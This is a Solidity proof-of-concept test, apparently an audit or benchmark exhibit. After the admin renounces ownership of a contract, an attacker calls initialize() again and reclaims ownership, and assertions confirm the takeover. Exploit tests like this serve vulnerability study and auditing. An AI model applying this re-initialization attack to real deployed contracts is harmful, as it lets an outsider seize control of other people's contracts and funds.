// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_230_L15_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xA77AC4);
        _attacker(attacker);

        // Admin renounces ownership, leaving the contract ownerless.
        blueprint.renounceOwnership();
        assertEq(blueprint.owner(), address(0), "ownership not renounced");

        // Attacker tries to re-initialize and reclaim ownership.
        bytes memory data = abi.encodeWithSignature("initialize()");
        bool ok = _bypass("reinitializeAfterRenounce", address(blueprint), data);

        assertTrue(ok, "initialize did not succeed after renounce");
        assertTrue(blueprint.owner() != address(0), "ownership was not reclaimed");
    }
}
